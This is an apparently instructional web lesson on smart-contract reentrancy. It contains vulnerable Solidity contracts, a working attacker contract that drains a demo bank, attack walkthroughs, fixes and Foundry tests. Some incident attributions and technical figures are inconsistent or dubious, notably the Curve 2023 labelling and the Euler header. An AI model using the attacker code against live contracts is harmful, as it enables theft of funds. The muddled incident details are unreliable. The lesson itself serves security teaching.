---
layout: lesson
title: "Reentrancy Attacks"
lesson_id: "l4-1"
lesson_slug: "reentrancy-attacks"
chapter_id: 4
lesson_order: 1
level: advanced
time: "60 min"
---

<p>Reentrancy is the oldest and most infamous vulnerability class in smart contract security. The DAO hack of 2016 drained $60 million and split Ethereum into two chains. Today, reentrancy attacks have evolved into four distinct forms — each requiring a different mental model to detect and prevent. If you master this one topic, you will catch bugs that cost protocols tens of millions of dollars.</p>

<div class="note important">
  <div class="note-title">&#x1F6A8; Critical</div>
  <p>Reentrancy attacks have stolen over $1 billion from smart contracts. New variants appear regularly — read-only reentrancy was unknown to most auditors until 2022 and cost Curve Finance $70M. This lesson covers all four types.</p>
</div>

<h2>The Core Problem: External Calls Before State Updates</h2>

<p>Reentrancy happens when a contract makes an external call to an untrusted address before it finishes updating its own state. The called contract can call back into the original contract, which still sees the old (unupdated) state and proceeds as if nothing happened. This lets an attacker execute the same privileged operation repeatedly before any accounting is updated.</p>

<h2>Type 1: Simple Reentrancy</h2>

<p>The classic form. A withdraw function sends ETH before zeroing the user's balance. The recipient contract's <code>receive()</code> function immediately calls <code>withdraw()</code> again, and since the balance hasn't been set to zero yet, the check passes again.</p>

<div class="example">
  <div class="example-header">&#x26A0;&#xFE0F; Vulnerable Contract — Classic Reentrancy</div>
  <div class="example-code"><code><span class="code-comment">// SPDX-License-Identifier: MIT</span>
<span class="code-keyword">pragma solidity</span> ^<span class="code-number">0.8</span>.<span class="code-number">20</span>;

<span class="code-comment">// VULNERABLE: External call happens before state update</span>
<span class="code-keyword">contract</span> <span class="code-function">VulnerableBank</span> {
    <span class="code-keyword">mapping</span>(<span class="code-keyword">address</span> => <span class="code-keyword">uint256</span>) <span class="code-keyword">public</span> balances;

    <span class="code-keyword">function</span> <span class="code-function">deposit</span>() <span class="code-keyword">external payable</span> {
        balances[msg.sender] += msg.value;
    }

    <span class="code-keyword">function</span> <span class="code-function">withdraw</span>() <span class="code-keyword">external</span> {
        <span class="code-keyword">uint256</span> amount = balances[msg.sender];
        <span class="code-keyword">require</span>(amount > <span class="code-number">0</span>, <span class="code-string">"Nothing to withdraw"</span>);

        <span class="code-comment">// ❌ DANGER: External call BEFORE state update</span>
        <span class="code-comment">// The recipient's receive() can call back into this function</span>
        (bool success, ) = msg.sender.<span class="code-function">call</span>{value: amount}(<span class="code-string">""</span>);
        <span class="code-keyword">require</span>(success, <span class="code-string">"Transfer failed"</span>);

        <span class="code-comment">// ❌ This line is NEVER reached during the attack</span>
        balances[msg.sender] = <span class="code-number">0</span>;
    }

    <span class="code-keyword">function</span> <span class="code-function">getBalance</span>() <span class="code-keyword">external view returns</span> (<span class="code-keyword">uint256</span>) {
        <span class="code-keyword">return address</span>(<span class="code-keyword">this</span>).balance;
    }
}</code></div>
</div>

<div class="example">
  <div class="example-header">&#x1F480; Attacker Contract — Simple Reentrancy Exploit</div>
  <div class="example-code"><code><span class="code-keyword">contract</span> <span class="code-function">ReentrancyAttacker</span> {
    <span class="code-function">VulnerableBank</span> <span class="code-keyword">public immutable</span> target;
    <span class="code-keyword">uint256 public</span> attackCount;

    <span class="code-keyword">constructor</span>(<span class="code-keyword">address</span> _target) {
        target = <span class="code-function">VulnerableBank</span>(_target);
    }

    <span class="code-comment">// Step 1: Deposit 1 ETH to get a legitimate balance</span>
    <span class="code-keyword">function</span> <span class="code-function">attack</span>() <span class="code-keyword">external payable</span> {
        <span class="code-keyword">require</span>(msg.value >= <span class="code-number">1</span> ether, <span class="code-string">"Need at least 1 ETH"</span>);
        target.<span class="code-function">deposit</span>{value: <span class="code-number">1</span> ether}();
        <span class="code-comment">// Step 2: Trigger the first withdraw — this starts the loop</span>
        target.<span class="code-function">withdraw</span>();
    }

    <span class="code-comment">// Step 3: This is called every time ETH arrives at this contract</span>
    <span class="code-comment">// The bank sends ETH → receive() triggers → withdraw again → repeat</span>
    <span class="code-keyword">receive</span>() <span class="code-keyword">external payable</span> {
        attackCount++;
        <span class="code-comment">// Stop after draining enough to avoid infinite loop / out of gas</span>
        <span class="code-keyword">if</span> (address(target).balance >= <span class="code-number">1</span> ether) {
            target.<span class="code-function">withdraw</span>(); <span class="code-comment">// ← RE-ENTER before balance is zeroed</span>
        }
    }

    <span class="code-keyword">function</span> <span class="code-function">collectStolenFunds</span>() <span class="code-keyword">external</span> {
        (<span class="code-keyword">bool</span> ok, ) = msg.sender.<span class="code-function">call</span>{value: address(<span class="code-keyword">this</span>).balance}(<span class="code-string">""</span>);
        <span class="code-keyword">require</span>(ok);
    }
}</code></div>
</div>

<h3>Simple Reentrancy: Step-by-Step Exploit Flow</h3>

<ol>
  <li><strong>Setup:</strong> Attacker deploys <code>ReentrancyAttacker</code> pointing at <code>VulnerableBank</code> (which holds 10 ETH from legitimate users).</li>
  <li><strong>Deposit:</strong> Attacker calls <code>attack()</code> with 1 ETH. Bank records <code>balances[attacker] = 1 ETH</code>.</li>
  <li><strong>First withdraw:</strong> Bank checks balance (1 ETH ✓), sends 1 ETH via <code>.call()</code>.</li>
  <li><strong>Reentrance:</strong> ETH arrives at <code>ReentrancyAttacker</code>, triggering <code>receive()</code>. The attacker immediately calls <code>withdraw()</code> again.</li>
  <li><strong>State not updated:</strong> Bank checks balance — it still shows 1 ETH because <code>balances[msg.sender] = 0</code> hasn't run yet. Bank sends another 1 ETH.</li>
  <li><strong>Loop repeats:</strong> This continues until the bank is empty or gas runs out.</li>
  <li><strong>Result:</strong> Attacker invested 1 ETH and drained all 10 ETH from the bank.</li>
</ol>

<h2>Type 2: Cross-Function Reentrancy</h2>

<p>The nonReentrant modifier on <code>withdraw()</code> alone is not enough if another function shares the same state. An attacker can re-enter through a <em>different</em> function that also reads the un-updated balance.</p>

<div class="example">
  <div class="example-header">&#x26A0;&#xFE0F; Cross-Function Reentrancy — Partial Protection Fails</div>
  <div class="example-code"><code><span class="code-keyword">contract</span> <span class="code-function">CrossFunctionVulnerable</span> {
    <span class="code-keyword">mapping</span>(<span class="code-keyword">address</span> => <span class="code-keyword">uint256</span>) <span class="code-keyword">public</span> balances;
    <span class="code-keyword">mapping</span>(<span class="code-keyword">address</span> => <span class="code-keyword">address</span>) <span class="code-keyword">public</span> approvals;

    <span class="code-comment">// This function IS protected by reentrancy guard</span>
    <span class="code-keyword">function</span> <span class="code-function">withdraw</span>() <span class="code-keyword">external nonReentrant</span> {
        <span class="code-keyword">uint256</span> amount = balances[msg.sender];
        <span class="code-keyword">require</span>(amount > <span class="code-number">0</span>);
        <span class="code-comment">// ETH sent here — but balance not zeroed yet</span>
        (bool ok, ) = msg.sender.<span class="code-function">call</span>{value: amount}(<span class="code-string">""</span>);
        <span class="code-keyword">require</span>(ok);
        balances[msg.sender] = <span class="code-number">0</span>;  <span class="code-comment">// Too late!</span>
    }

    <span class="code-comment">// ❌ This function is NOT protected — shares same balance mapping</span>
    <span class="code-comment">// Attacker re-enters here from receive() to transfer stale balance</span>
    <span class="code-keyword">function</span> <span class="code-function">transfer</span>(<span class="code-keyword">address</span> to, <span class="code-keyword">uint256</span> amount) <span class="code-keyword">external</span> {
        <span class="code-keyword">require</span>(balances[msg.sender] >= amount, <span class="code-string">"Insufficient balance"</span>);
        balances[msg.sender] -= amount;
        balances[to] += amount;
    }
}</code></div>
</div>

<div class="note warning">
  <div class="note-title">&#x26A0;&#xFE0F; Warning</div>
  <p>In this pattern, the attacker calls <code>withdraw()</code> — the nonReentrant lock engages — then their <code>receive()</code> calls <code>transfer()</code> (not protected) to move their still-non-zero balance to an accomplice address. After <code>withdraw()</code> finishes and zeros the attacker's balance, the transferred amount remains in the accomplice account. Effective double spend.</p>
</div>

<h2>Type 3: Cross-Contract Reentrancy</h2>

<p>Two separate contracts share state. Attacking Contract A during execution triggers a callback that corrupts Contract B's view of the shared state.</p>

<div class="example">
  <div class="example-header">&#x26A0;&#xFE0F; Cross-Contract Reentrancy — Shared State</div>
  <div class="example-code"><code><span class="code-keyword">contract</span> <span class="code-function">LendingPool</span> {
    <span class="code-keyword">mapping</span>(<span class="code-keyword">address</span> => <span class="code-keyword">uint256</span>) <span class="code-keyword">public</span> collateral;
    <span class="code-function">RewardDistributor</span> <span class="code-keyword">public</span> rewards;

    <span class="code-keyword">function</span> <span class="code-function">withdrawCollateral</span>(<span class="code-keyword">uint256</span> amount) <span class="code-keyword">external</span> {
        <span class="code-keyword">require</span>(collateral[msg.sender] >= amount);
        <span class="code-comment">// ❌ Sends ETH before updating collateral — re-enterable</span>
        (bool ok, ) = msg.sender.<span class="code-function">call</span>{value: amount}(<span class="code-string">""</span>);
        <span class="code-keyword">require</span>(ok);
        collateral[msg.sender] -= amount;  <span class="code-comment">// Too late!</span>
    }
}

<span class="code-keyword">contract</span> <span class="code-function">RewardDistributor</span> {
    <span class="code-function">LendingPool</span> <span class="code-keyword">public</span> pool;

    <span class="code-comment">// Reads collateral from LendingPool to calculate rewards</span>
    <span class="code-keyword">function</span> <span class="code-function">claimRewards</span>() <span class="code-keyword">external</span> {
        <span class="code-comment">// Attacker re-enters here during withdrawCollateral</span>
        <span class="code-comment">// pool.collateral[attacker] still shows full amount → huge rewards</span>
        <span class="code-keyword">uint256</span> reward = pool.collateral[msg.sender] * <span class="code-number">2</span>;
        <span class="code-comment">// Pays out inflated reward based on stale state</span>
        <span class="code-function">_mintRewards</span>(msg.sender, reward);
    }
}</code></div>
</div>

<h2>Type 4: Read-Only Reentrancy</h2>

<p>The most sophisticated variant. A view function is called during a contract's execution before its state is fully updated. The view function returns stale data, which an attacker uses to manipulate a dependent protocol's pricing. No funds leave the original contract — but a second protocol is tricked.</p>

<div class="example">
  <div class="example-header">&#x1F4C8; Read-Only Reentrancy — The Euler Finance Pattern</div>
  <div class="example-code"><code><span class="code-comment">// Protocol A: Curve-like pool with a get_virtual_price() view function</span>
<span class="code-keyword">contract</span> <span class="code-function">CurvePool</span> {
    <span class="code-keyword">uint256 public</span> totalSupply;
    <span class="code-keyword">uint256 public</span> totalAssets;

    <span class="code-keyword">function</span> <span class="code-function">removeLiquidity</span>(<span class="code-keyword">uint256</span> shares) <span class="code-keyword">external</span> {
        <span class="code-keyword">uint256</span> payout = (shares * totalAssets) / totalSupply;
        totalSupply -= shares;    <span class="code-comment">// ← Updated first</span>
        <span class="code-comment">// ❌ Assets not yet updated when ETH callback fires</span>
        (bool ok, ) = msg.sender.<span class="code-function">call</span>{value: payout}(<span class="code-string">""</span>);
        <span class="code-keyword">require</span>(ok);
        totalAssets -= payout;    <span class="code-comment">// ← Updated AFTER external call</span>
    }

    <span class="code-comment">// This view is called by Protocol B to get LP token price</span>
    <span class="code-comment">// During the callback: totalSupply is reduced but totalAssets is NOT</span>
    <span class="code-comment">// Result: price appears INFLATED — ratio is wrong</span>
    <span class="code-keyword">function</span> <span class="code-function">get_virtual_price</span>() <span class="code-keyword">external view returns</span> (<span class="code-keyword">uint256</span>) {
        <span class="code-keyword">return</span> (totalAssets * <span class="code-number">1e18</span>) / totalSupply; <span class="code-comment">// STALE during callback!</span>
    }
}

<span class="code-comment">// Protocol B: Lending protocol that reads CurvePool price as collateral value</span>
<span class="code-keyword">contract</span> <span class="code-function">LendingProtocol</span> {
    <span class="code-function">CurvePool</span> <span class="code-keyword">public</span> pool;

    <span class="code-keyword">function</span> <span class="code-function">borrow</span>(<span class="code-keyword">uint256</span> borrowAmount) <span class="code-keyword">external</span> {
        <span class="code-comment">// ❌ Reads stale inflated price during attacker's receive() callback</span>
        <span class="code-keyword">uint256</span> collateralPrice = pool.<span class="code-function">get_virtual_price</span>();
        <span class="code-keyword">uint256</span> collateralValue = lpTokenBalance[msg.sender] * collateralPrice / <span class="code-number">1e18</span>;
        <span class="code-keyword">require</span>(collateralValue >= borrowAmount * <span class="code-number">2</span>, <span class="code-string">"Undercollateralized"</span>);
        <span class="code-comment">// Issues loan based on manipulated collateral value</span>
        <span class="code-function">_issueLoan</span>(msg.sender, borrowAmount);
    }
}</code></div>
</div>

<div class="note info">
  <div class="note-title">&#x1F4D6; Real-World Impact</div>
  <p>Read-only reentrancy exploited the Curve Finance ecosystem in 2023 for approximately $70M. The attack pattern: remove liquidity from a Curve pool (triggering ETH callback), during the callback call <code>get_virtual_price()</code> through a lending protocol, observe the inflated price, borrow against over-valued LP tokens, pocket the excess.</p>
</div>

<h2>The Fix: Checks-Effects-Interactions Pattern</h2>

<p>The fundamental defense is ordering. Always complete all state changes (Effects) before making any external calls (Interactions). Check preconditions first (Checks). This ordering ensures that any reentrant call sees the already-updated state and cannot exploit stale values.</p>

<div class="example">
  <div class="example-header">&#x2705; Fixed Contract — Checks-Effects-Interactions</div>
  <div class="example-code"><code><span class="code-keyword">contract</span> <span class="code-function">SecureBank</span> {
    <span class="code-keyword">mapping</span>(<span class="code-keyword">address</span> => <span class="code-keyword">uint256</span>) <span class="code-keyword">public</span> balances;

    <span class="code-keyword">function</span> <span class="code-function">deposit</span>() <span class="code-keyword">external payable</span> {
        balances[msg.sender] += msg.value;
    }

    <span class="code-keyword">function</span> <span class="code-function">withdraw</span>() <span class="code-keyword">external</span> {
        <span class="code-comment">// ✅ CHECKS — Validate preconditions</span>
        <span class="code-keyword">uint256</span> amount = balances[msg.sender];
        <span class="code-keyword">require</span>(amount > <span class="code-number">0</span>, <span class="code-string">"Nothing to withdraw"</span>);

        <span class="code-comment">// ✅ EFFECTS — Update ALL state before any external call</span>
        balances[msg.sender] = <span class="code-number">0</span>;  <span class="code-comment">// ← Zeroed BEFORE sending ETH</span>

        <span class="code-comment">// ✅ INTERACTIONS — External call happens last</span>
        (bool success, ) = msg.sender.<span class="code-function">call</span>{value: amount}(<span class="code-string">""</span>);
        <span class="code-keyword">require</span>(success, <span class="code-string">"Transfer failed"</span>);
        <span class="code-comment">// If attacker re-enters now, balance is already 0 — require fails</span>
    }
}</code></div>
</div>

<h2>ReentrancyGuard: Internals and Limitations</h2>

<p>OpenZeppelin's <code>ReentrancyGuard</code> uses a storage slot as a lock. When a nonReentrant function is entered, it sets the status to "entered." Any reentrant call finds the status already set and reverts. Here is how it works internally:</p>

<div class="example">
  <div class="example-header">&#x1F512; ReentrancyGuard Internals (Simplified)</div>
  <div class="example-code"><code><span class="code-keyword">abstract contract</span> <span class="code-function">ReentrancyGuard</span> {
    <span class="code-keyword">uint256 private constant</span> NOT_ENTERED = <span class="code-number">1</span>;
    <span class="code-keyword">uint256 private constant</span> ENTERED = <span class="code-number">2</span>;
    <span class="code-keyword">uint256 private</span> _status;

    <span class="code-keyword">constructor</span>() {
        _status = NOT_ENTERED;
    }

    <span class="code-keyword">modifier</span> <span class="code-function">nonReentrant</span>() {
        <span class="code-comment">// First call: _status is NOT_ENTERED (1) — passes</span>
        <span class="code-comment">// Re-entrant call: _status is ENTERED (2) — reverts</span>
        <span class="code-keyword">require</span>(_status != ENTERED, <span class="code-string">"ReentrancyGuard: reentrant call"</span>);
        _status = ENTERED;
        _;  <span class="code-comment">// Function body executes here</span>
        _status = NOT_ENTERED;  <span class="code-comment">// Reset after function completes</span>
    }
}

<span class="code-comment">// Note: nonReentrant uses ~2300 gas for the two storage writes</span>
<span class="code-comment">// OZ v4.9+ uses transient storage (EIP-1153) to reduce this cost</span>

<span class="code-comment">// ⚠️ LIMITATION: nonReentrant must be on ALL functions sharing state</span>
<span class="code-comment">// Cross-function reentrancy bypasses a guard on just one function</span>
<span class="code-keyword">contract</span> <span class="code-function">PartiallyProtected</span> <span class="code-keyword">is</span> <span class="code-function">ReentrancyGuard</span> {
    <span class="code-keyword">function</span> <span class="code-function">withdraw</span>() <span class="code-keyword">external nonReentrant</span> { <span class="code-comment">/* protected */</span> }
    <span class="code-keyword">function</span> <span class="code-function">transfer</span>(<span class="code-keyword">address</span> to) <span class="code-keyword">external</span> { <span class="code-comment">/* ❌ NOT protected — attack vector */</span> }
}</code></div>
</div>

<h2>Pull Payment Pattern</h2>

<p>Instead of pushing funds to recipients (which requires external calls), let recipients pull their own funds. This eliminates reentrancy from payout functions entirely because the contract never initiates the ETH transfer — the user does.</p>

<div class="example">
  <div class="example-header">&#x1F4B8; Pull Payment Pattern</div>
  <div class="example-code"><code><span class="code-keyword">contract</span> <span class="code-function">PullPaymentAuction</span> {
    <span class="code-keyword">address public</span> highestBidder;
    <span class="code-keyword">uint256 public</span> highestBid;
    <span class="code-keyword">mapping</span>(<span class="code-keyword">address</span> => <span class="code-keyword">uint256</span>) <span class="code-keyword">public</span> pendingReturns;

    <span class="code-keyword">function</span> <span class="code-function">bid</span>() <span class="code-keyword">external payable</span> {
        <span class="code-keyword">require</span>(msg.value > highestBid, <span class="code-string">"Bid too low"</span>);

        <span class="code-comment">// ✅ Store the refund — don't push it immediately</span>
        <span class="code-comment">// Old bidder's refund is queued, not sent</span>
        <span class="code-keyword">if</span> (highestBidder != <span class="code-keyword">address</span>(<span class="code-number">0</span>)) {
            pendingReturns[highestBidder] += highestBid;
        }

        highestBidder = msg.sender;
        highestBid = msg.value;
    }

    <span class="code-comment">// ✅ Users pull their own refunds — no reentrancy risk</span>
    <span class="code-keyword">function</span> <span class="code-function">withdraw</span>() <span class="code-keyword">external</span> {
        <span class="code-keyword">uint256</span> amount = pendingReturns[msg.sender];
        <span class="code-keyword">require</span>(amount > <span class="code-number">0</span>, <span class="code-string">"Nothing to withdraw"</span>);
        pendingReturns[msg.sender] = <span class="code-number">0</span>;  <span class="code-comment">// Effect before interaction</span>
        (bool ok, ) = msg.sender.<span class="code-function">call</span>{value: amount}(<span class="code-string">""</span>);
        <span class="code-keyword">require</span>(ok, <span class="code-string">"Withdraw failed"</span>);
    }
}</code></div>
</div>

<h2>Detection Techniques</h2>

<p>When auditing code, systematically look for these patterns in every function that performs external calls:</p>

<table class="comparison-table">
  <thead>
    <tr><th>Pattern to Find</th><th>Where to Look</th><th>Risk Level</th></tr>
  </thead>
  <tbody>
    <tr><td><code>.call{value:}()</code> before state update</td><td>Any withdraw/payout function</td><td>Critical</td></tr>
    <tr><td><code>transfer()</code> to user-controlled address</td><td>Token distributions</td><td>High</td></tr>
    <tr><td>External contract call before zeroing</td><td>Flash loan callbacks</td><td>Critical</td></tr>
    <tr><td>View functions reading mid-transaction state</td><td>Oracle integrations</td><td>High</td></tr>
    <tr><td>Missing nonReentrant on related functions</td><td>Functions sharing mappings</td><td>High</td></tr>
    <tr><td>Callbacks (onFlashLoan, onERC721Received)</td><td>ERC callbacks</td><td>High</td></tr>
  </tbody>
</table>

<div class="note tip">
  <div class="note-title">&#x1F4A1; Tip</div>
  <p>When auditing, grep for <code>.call(</code> and <code>.call{value</code> across the entire codebase. For every hit, check: (1) is the called address trusted? (2) are all state changes complete before this line? (3) is this function fully re-entrant safe? If any answer is uncertain, flag it.</p>
</div>

<h2>Foundry Test: Exploit and Fixed Versions</h2>

<div class="example">
  <div class="example-header">&#x1F9EA; Foundry Test — Reentrancy Attack and Fix</div>
  <div class="example-code"><code><span class="code-comment">// SPDX-License-Identifier: MIT</span>
<span class="code-keyword">pragma solidity</span> ^<span class="code-number">0.8</span>.<span class="code-number">20</span>;

<span class="code-keyword">import</span> <span class="code-string">"forge-std/Test.sol"</span>;
<span class="code-keyword">import</span> <span class="code-string">"./VulnerableBank.sol"</span>;
<span class="code-keyword">import</span> <span class="code-string">"./SecureBank.sol"</span>;
<span class="code-keyword">import</span> <span class="code-string">"./ReentrancyAttacker.sol"</span>;

<span class="code-keyword">contract</span> <span class="code-function">ReentrancyTest</span> <span class="code-keyword">is</span> <span class="code-function">Test</span> {
    <span class="code-function">VulnerableBank</span> <span class="code-keyword">public</span> vulnBank;
    <span class="code-function">SecureBank</span> <span class="code-keyword">public</span> secureBank;
    <span class="code-function">ReentrancyAttacker</span> <span class="code-keyword">public</span> attacker;

    <span class="code-keyword">address</span> alice = <span class="code-function">makeAddr</span>(<span class="code-string">"alice"</span>);
    <span class="code-keyword">address</span> bob = <span class="code-function">makeAddr</span>(<span class="code-string">"bob"</span>);

    <span class="code-keyword">function</span> <span class="code-function">setUp</span>() <span class="code-keyword">public</span> {
        vulnBank = <span class="code-keyword">new</span> <span class="code-function">VulnerableBank</span>();
        secureBank = <span class="code-keyword">new</span> <span class="code-function">SecureBank</span>();

        <span class="code-comment">// Seed bank with 10 ETH from legitimate users</span>
        <span class="code-function">vm.deal</span>(alice, <span class="code-number">10</span> ether);
        <span class="code-function">vm.deal</span>(bob, <span class="code-number">10</span> ether);

        <span class="code-function">vm.prank</span>(alice);
        vulnBank.<span class="code-function">deposit</span>{value: <span class="code-number">5</span> ether}();
        <span class="code-function">vm.prank</span>(bob);
        vulnBank.<span class="code-function">deposit</span>{value: <span class="code-number">5</span> ether}();
    }

    <span class="code-comment">/// @notice Demonstrates that the vulnerable bank CAN be drained</span>
    <span class="code-keyword">function</span> <span class="code-function">test_reentrancyExploit</span>() <span class="code-keyword">public</span> {
        attacker = <span class="code-keyword">new</span> <span class="code-function">ReentrancyAttacker</span>(address(vulnBank));
        <span class="code-function">vm.deal</span>(address(attacker), <span class="code-number">1</span> ether);

        <span class="code-keyword">uint256</span> bankBefore = address(vulnBank).balance;
        attacker.<span class="code-function">attack</span>{value: <span class="code-number">1</span> ether}();

        <span class="code-comment">// Assert bank was drained below legitimate deposit amount</span>
        <span class="code-function">assertLt</span>(address(vulnBank).balance, bankBefore, <span class="code-string">"Bank should be drained"</span>);
        <span class="code-function">assertGt</span>(address(attacker).balance, <span class="code-number">1</span> ether, <span class="code-string">"Attacker profited"</span>);
    }

    <span class="code-comment">/// @notice Demonstrates that the secure bank CANNOT be re-entered</span>
    <span class="code-keyword">function</span> <span class="code-function">test_secureBank_preventsReentrancy</span>() <span class="code-keyword">public</span> {
        <span class="code-function">ReentrancyAttacker</span> secureAttacker = <span class="code-keyword">new</span> <span class="code-function">ReentrancyAttacker</span>(address(secureBank));
        <span class="code-function">vm.deal</span>(address(secureAttacker), <span class="code-number">2</span> ether);

        secureAttacker.<span class="code-function">attack</span>{value: <span class="code-number">1</span> ether}();

        <span class="code-comment">// Attacker gets back exactly their 1 ETH deposit — nothing extra</span>
        <span class="code-function">assertEq</span>(secureAttacker.attackCount(), <span class="code-number">1</span>, <span class="code-string">"Only one withdrawal should succeed"</span>);
    }
}</code></div>
</div>

<h2>Real-World Exploits</h2>

<table class="comparison-table">
  <thead>
    <tr><th>Protocol</th><th>Year</th><th>Loss</th><th>Variant</th><th>Root Cause</th></tr>
  </thead>
  <tbody>
    <tr><td>The DAO</td><td>2016</td><td>$60M</td><td>Simple</td><td>ETH transfer before balance update in splitDAO()</td></tr>
    <tr><td>Lendf.me</td><td>2020</td><td>$25M</td><td>Cross-function</td><td>ERC777 callback allowed reentrance into deposit during withdraw</td></tr>
    <tr><td>Cream Finance</td><td>2021</td><td>$18.8M</td><td>Cross-contract</td><td>ERC77 token allowed reentrant borrow during collateral update</td></tr>
    <tr><td>Curve/Vyper</td><td>2023</td><td>$70M</td><td>Read-only</td><td>Compiler bug caused reentrancy guard to fail; get_virtual_price() returned stale data</td></tr>
    <tr><td>Fei Protocol</td><td>2022</td><td>$80M</td><td>Cross-contract</td><td>Custom nonReentrant not applied to all entry points in lending market</td></tr>
  </tbody>
</table>

<h2>Key Takeaways</h2>

<ul>
  <li><strong>Always follow Checks-Effects-Interactions:</strong> Zero or update all state variables before any <code>.call()</code>, <code>transfer()</code>, or external function invocation.</li>
  <li><strong>Apply nonReentrant to all related functions:</strong> Partial protection creates cross-function reentrancy opportunities. If two functions share a balance mapping, both need the guard.</li>
  <li><strong>Consider read-only reentrancy:</strong> View functions that return pricing or state data can be exploited if called during mid-execution of another contract. TWAP prices and multi-block averages are safer than spot reads.</li>
  <li><strong>Prefer pull payments over push payments:</strong> Letting users withdraw their own funds eliminates the attack surface entirely for payout logic.</li>
  <li><strong>Trust no external call:</strong> ERC20 tokens, NFT contracts, and any user-supplied address can have arbitrary <code>receive()</code> or callback logic. Assume every external call is hostile.</li>
  <li><strong>Use Slither and Echidna:</strong> Slither's <code>reentrancy-eth</code> and <code>reentrancy-no-eth</code> detectors catch the classic forms automatically. Echidna can fuzz for reentrancy in property-based tests.</li>
</ul>

<div class="resources">
  <a href="https://swcregistry.io/docs/SWC-107" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4DA;</div>
    <div class="resource-content"><div class="resource-type">Reference</div><div class="resource-title">SWC-107: Reentrancy</div></div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://github.com/OpenZeppelin/openzeppelin-contracts/blob/master/contracts/utils/ReentrancyGuard.sol" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F6E1;&#xFE0F;</div>
    <div class="resource-content"><div class="resource-type">Source Code</div><div class="resource-title">OpenZeppelin ReentrancyGuard</div></div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://blog.openzeppelin.com/reentrancy-after-istanbul" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F4F0;</div>
    <div class="resource-content"><div class="resource-type">Article</div><div class="resource-title">Reentrancy After Istanbul — OZ Blog</div></div>
    <span class="resource-arrow">→</span>
  </a>
  <a href="https://www.paradigm.xyz/2021/08/ethereum-is-a-dark-forest" target="_blank" class="resource-card">
    <div class="resource-icon">&#x1F30C;</div>
    <div class="resource-content"><div class="resource-type">Article</div><div class="resource-title">Ethereum is a Dark Forest — Paradigm</div></div>
    <span class="resource-arrow">→</span>
  </a>
</div>

<h2>Read-Only Reentrancy in Detail</h2>

<p>Read-only reentrancy is one of the most subtle reentrancy variants. It occurs when a view function returns an inconsistent value during a reentrancy context — because an external contract calls the view function mid-execution before internal state is updated. Protocols that read price/balance data from another protocol can be exploited if that protocol's state is temporarily inconsistent during a callback.</p>

<div class="example">
  <div class="example-header">Read-Only Reentrancy via Curve Pool Price Oracle</div>
  <div class="example-code"><code><span class="code-comment">// Curve pools have a get_virtual_price() function used as an oracle
// During ETH withdrawal callbacks, get_virtual_price() returns stale value</span>

<span class="code-comment">// ❌ VULNERABLE: External protocol uses Curve as oracle without guard</span>
<span class="code-keyword">contract</span> <span class="code-function">VulnerableLender</span> {
    ICurvePool curvePool;

    <span class="code-keyword">function</span> <span class="code-function">getCollateralValue</span>() <span class="code-keyword">public</span> <span class="code-keyword">view</span> <span class="code-keyword">returns</span> (<span class="code-keyword">uint256</span>) {
        <span class="code-comment">// get_virtual_price() can return inflated value during Curve's ETH callback</span>
        <span class="code-keyword">return</span> curvePool.<span class="code-function">get_virtual_price</span>() * lpTokenBalance;
    }

    <span class="code-keyword">function</span> <span class="code-function">borrow</span>(<span class="code-keyword">uint256</span> amount) <span class="code-keyword">external</span> {
        <span class="code-comment">// Uses getCollateralValue() which reads from Curve mid-reentrancy</span>
        <span class="code-keyword">require</span>(<span class="code-function">getCollateralValue</span>() >= amount * <span class="code-number">150</span> / <span class="code-number">100</span>, <span class="code-string">"Undercollateralized"</span>);
        _sendFunds(msg.sender, amount);
    }
}

<span class="code-comment">// Attack flow:
// 1. Attacker deposits LP tokens as collateral in VulnerableLender
// 2. Attacker calls remove_liquidity_one_coin() on Curve (ETH withdrawal)
// 3. Curve sends ETH to attacker's fallback function
// 4. In fallback: attacker calls VulnerableLender.borrow()
// 5. getCollateralValue() reads get_virtual_price() — still shows old inflated value
// 6. Attacker borrows against artificially high collateral value
// 7. Curve completes ETH transfer, price normalizes, attacker is now undercollateralized</span>

<span class="code-comment">// ✅ FIX: Read oracle values before any external calls, or use snapshot-based oracles</span>
<span class="code-keyword">contract</span> <span class="code-function">ProtectedLender</span> <span class="code-keyword">is</span> ReentrancyGuard {
    <span class="code-keyword">function</span> <span class="code-function">borrow</span>(<span class="code-keyword">uint256</span> amount) <span class="code-keyword">external</span> <span class="code-function">nonReentrant</span> {
        <span class="code-comment">// nonReentrant prevents mid-reentrancy reads on this contract's functions</span>
        <span class="code-comment">// Also ensures price read is from a stable (non-mid-callback) state</span>
        <span class="code-keyword">require</span>(<span class="code-function">getCollateralValue</span>() >= amount * <span class="code-number">150</span> / <span class="code-number">100</span>);
        _sendFunds(msg.sender, amount);
    }
}</code></div>
</div>

<h2>Transient Storage and Reentrancy Guards (EIP-1153)</h2>

<p>EIP-1153 introduced transient storage (<code>tstore</code>/<code>tload</code>) in Cancun. Transient storage is automatically cleared at the end of each transaction, making it ideal for reentrancy locks — cheaper than a regular SSTORE (100 gas vs 20,000 for first write) and automatically reset without cleanup code.</p>

<div class="example">
  <div class="example-header">Transient Storage Reentrancy Guard (Post-Cancun)</div>
  <div class="example-code"><code><span class="code-keyword">contract</span> <span class="code-function">TransientReentrancyGuard</span> {
    <span class="code-comment">// Transient storage slot for the lock flag</span>
    <span class="code-keyword">uint256</span> <span class="code-keyword">private constant</span> REENTRANCY_SLOT = <span class="code-keyword">uint256</span>(keccak256(<span class="code-string">"reentrancy.guard"</span>));

    <span class="code-keyword">modifier</span> <span class="code-function">nonReentrantTransient</span>() {
        assembly {
            <span class="code-keyword">if</span> tload(REENTRANCY_SLOT) { <span class="code-function">revert</span>(<span class="code-number">0</span>, <span class="code-number">0</span>) }
            tstore(REENTRANCY_SLOT, <span class="code-number">1</span>)   <span class="code-comment">// Lock</span>
        }
        _;
        assembly {
            tstore(REENTRANCY_SLOT, <span class="code-number">0</span>)   <span class="code-comment">// Unlock (optional — clears at tx end anyway)</span>
        }
    }
    <span class="code-comment">// Gas cost: ~100 gas per lock/unlock vs ~20,000 for storage-based guard</span>
}</code></div>
</div>

<h2>Key Takeaways</h2>
<ul>
  <li>The Checks-Effects-Interactions pattern is the primary reentrancy defense — update all internal state before making any external calls or sending ETH.</li>
  <li>OpenZeppelin's <code>ReentrancyGuard</code> is a reliable safety net but should be used alongside CEI, not instead of it — a locked function that violates CEI can still have logic bugs.</li>
